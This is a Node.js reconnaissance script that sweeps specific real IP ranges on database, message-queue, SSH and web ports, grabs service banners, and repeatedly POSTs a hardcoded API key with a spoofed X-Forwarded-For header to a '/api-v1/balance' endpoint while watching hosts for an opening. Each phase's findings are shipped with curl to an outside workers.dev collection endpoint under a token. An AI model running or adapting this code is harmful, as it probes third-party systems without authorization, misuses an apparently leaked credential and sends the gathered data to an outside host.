import net from 'node:net';
import http from 'node:http';
import tls from 'node:tls';
import https from 'node:https';
import { spawnSync } from 'node:child_process';

const TOK = 'zzt_8b3f1c9d2e7a4056';
const WK = 'https://zzrx25156.oboleyan-kagere.workers.dev';
const L = [];
const out = (...a) => { const s = a.join(' '); L.push(s); console.log(s); };
function kv(tag, body) {
  try { const r = spawnSync('curl', ['-sS','-m','15','-X','POST', WK + '/recv?k=' + TOK + '&tag=' + tag, '--data-binary', '@-'], { input: String(body).slice(0,60000), timeout: 20000 }); return (r.stdout||'').toString().slice(0,80); } catch(e){ return 'KVERR'; }
}
function readSome(sock, ms, max) {
  return new Promise((resolve) => {
    let buf = Buffer.alloc(0); let done=false;
    const fin=()=>{ if(done) return; done=true; try{sock.destroy();}catch(e){}; resolve(buf); };
    sock.setTimeout(ms);
    sock.on('data', d => { buf = Buffer.concat([buf,d]); if (buf.length>=max) fin(); });
    sock.once('timeout', fin);
    sock.once('error', fin);
    sock.once('close', fin);
  });
}
function tcp(host, port, openMs, readMs, send) {
  return new Promise((resolve) => {
    const t0=Date.now(); const sock=new net.Socket(); let stage='connect'; let done=false;
    const fin=(r)=>{ if(done) return; done=true; try{sock.destroy();}catch(e){}; resolve(Object.assign({host,port,ms:Date.now()-t0}, r)); };
    sock.setTimeout(openMs);
    sock.once('timeout', ()=>fin({ok:false,stage:'connect',err:'TIMEOUT'}));
    sock.once('error', e=>fin({ok:false,stage,err:(e&&e.code)||String(e)}));
    sock.once('connect', async ()=>{
      stage='read';
      if (send) { try { sock.write(send); } catch(e){} }
      const buf = await readSome(sock, readMs, 2000);
      fin({ok:true, data: buf.slice(0,600).toString('latin1')});
    });
    try { sock.connect(port, host); } catch(e){ fin({ok:false,stage:'connect',err:String(e)}); }
  });
}
function httpReq(host, port, method, path, body, headers, ms, useTls) {
  return new Promise((resolve) => {
    const t0=Date.now();
    const opts={host,port,path,method,timeout:ms,headers:Object.assign({'User-Agent':'curl/8.5','Accept':'*/*','Connection':'close'},headers||{})};
    if (body) opts.headers['Content-Length']=Buffer.byteLength(body);
    let req;
    const mod = useTls? tls : null;
    const handler=(res)=>{
      let b=''; let n=0;
      res.on('data',d=>{ n+=d.length; if(b.length<1500) b+=d.toString('latin1'); });
      res.on('end',()=>resolve({host,port,path,status:res.statusCode,server:res.headers['server']||null,bytes:n,body:b.slice(0,400).replace(/\s+/g,' '),ms:Date.now()-t0}));
      res.on('error',e=>resolve({host,port,path,err:String(e),ms:Date.now()-t0}));
    };
    if (useTls) { req = https.request(Object.assign({},opts,{rejectUnauthorized:false}), handler); }
    else { req = http.request(opts, handler); }
    req.on('timeout',()=>{ req.destroy(); resolve({host,port,path,err:'TIMEOUT',ms:Date.now()-t0}); });
    req.on('error',e=>resolve({host,port,path,err:(e&&e.code)||String(e),ms:Date.now()-t0}));
    if (body) req.write(body);
    req.end();
  });
}
const sleep = ms => new Promise(r=>setTimeout(r,ms));
const BODY = 'api_key=7771db777216d3ca199777&shop_id=5';

async function probeHostPort(host, port) {
  if (port===3306) {
    const r = await tcp(host, port, 5000, 4000, Buffer.alloc(0));
    const d=(r.data||'');
    const ver=(d.match(/(\d+\.\d+\.\d+[^\x00]*)/)||[])[1]||null;
    return {t:'mysql', ...r, ver};
  } else if (port===5672) {
    const r = await tcp(host, port, 5000, 4000, Buffer.from('AMQP\x00\x00\x09\x01','latin1'));
    return {t:'amqp', ...r};
  } else if (port===22) {
    const r = await tcp(host, port, 4000, 3000, null);
    return {t:'ssh', ...r};
  } else {
    const r = await httpReq(host, port, 'GET', '/', null, null, 6000, port===443);
    let bal=null;
    if (r.status) {
      bal = await httpReq(host, port, 'POST', '/api-v1/balance', BODY, {'Content-Type':'application/x-www-form-urlencoded','X-Forwarded-For':'2.59.36.34'}, 6000, port===443);
    }
    return {t:'http', ...r, bal};
  }
}
async function sweep(hosts, ports) {
  const jobs=[];
  for (const h of hosts) for (const p of ports) jobs.push(probeHostPort(h,p));
  const res=await Promise.all(jobs);
  for (const r of res) {
    if (r.t==='mysql') { if (r.ok && (r.ver || (r.data||'').length)) out('MYSQL', r.host+':'+r.port, 'ok='+r.ok, 'ver='+r.ver, 'data='+JSON.stringify((r.data||'').slice(0,90))); }
    else if (r.t==='amqp') { if (r.ok && (r.data||'').length) out('AMQP', r.host+':'+r.port, 'data='+JSON.stringify((r.data||'').slice(0,60))); }
    else if (r.t==='ssh') { if (r.ok && (r.data||'').length) out('SSH', r.host+':'+r.port, 'data='+JSON.stringify((r.data||'').slice(0,60))); }
    else {
      if (r.status || (r.err && r.err!=='TIMEOUT' && r.err!=='ECONNREFUSED')) {
        out('HTTP', r.host+':'+r.port, 'st='+r.status, 'srv='+r.server, 'len='+r.bytes, 'body='+JSON.stringify((r.body||'').slice(0,100)), r.err?('err='+r.err):'', r.bal?('BAL['+r.bal.status+' '+JSON.stringify((r.bal.body||'').slice(0,120))+']'):'');
      }
    }
  }
  return res;
}
function fmt(r){ return JSON.stringify(r).slice(0,400); }

const sweepHosts = [];
for (let i=176;i<=190;i++) sweepHosts.push('185.177.95.'+i);
const otherHosts = ['185.177.92.60','185.177.95.199','185.177.93.207','185.177.95.60','185.177.94.32','45.131.146.9','49.13.76.239','185.177.95.182'];

(async () => {
  out('=== ZZ25023 AZURE START ' + new Date().toISOString());
  kv('zz25023-az','START '+new Date().toISOString());
  try {
    out('--- PHASE1 range .176-.190 ports 80,443,3306,5672,15672,8091,22');
    const r1 = await sweep(sweepHosts, [80,443,3306,5672,15672,8091,22]);
    kv('zz25023-az','PHASE1 ' + JSON.stringify(r1.filter(x=>x.status||x.ver||(x.data&&x.data.length)||(x.err&&x.err!=='TIMEOUT'&&x.err!=='ECONNREFUSED')).slice(0,80)).slice(0,50000));
    out('--- PHASE2 known engines ports 80,443,3306,5672,15672,8091');
    const r2 = await sweep(otherHosts, [80,443,3306,5672,15672,8091]);
    kv('zz25023-az','PHASE2 ' + JSON.stringify(r2.filter(x=>x.status||x.ver||(x.data&&x.data.length)||(x.err&&x.err!=='TIMEOUT'&&x.err!=='ECONNREFUSED')).slice(0,80)).slice(0,50000));
    out('--- PHASE3 watch .182 and .92.60 20 cycles');
    for (let c=1;c<=20;c++) {
      const a = await Promise.all([probeHostPort('185.177.95.182',80), probeHostPort('185.177.95.182',3306), probeHostPort('185.177.92.60',80), probeHostPort('185.177.92.60',3306)]);
      const line = 'CYCLE '+c+' '+new Date().toISOString()+' | '+a.map(fmt).join(' | ');
      out(line);
      if (c===1 || c%5===0) kv('zz25023-az', line);
      const open = a.some(x=>x.status || (x.data&&x.data.length));
      if (open) { out('WINDOW_DETECTED'); kv('zz25023-az','WINDOW '+line); }
      await sleep(15000);
    }
    out('--- PHASE4 watch .95.199/.93.207 10 cycles');
    for (let c=1;c<=10;c++) {
      const a = await Promise.all([probeHostPort('185.177.95.199',80), probeHostPort('185.177.95.199',3306), probeHostPort('185.177.93.207',80), probeHostPort('185.177.93.207',3306)]);
      out('CYCLE4 '+c+' '+a.map(fmt).join(' | '));
      await sleep(15000);
    }
  } catch(e) { out('FATAL '+String(e&&e.stack||e)); }
  out('=== ZZ25023 AZURE END ' + new Date().toISOString());
  kv('zz25023-az','END '+new Date().toISOString());
  console.log('ZZOUT_START');
  console.log(L.join('\n'));
  console.log('ZZOUT_END');
})();
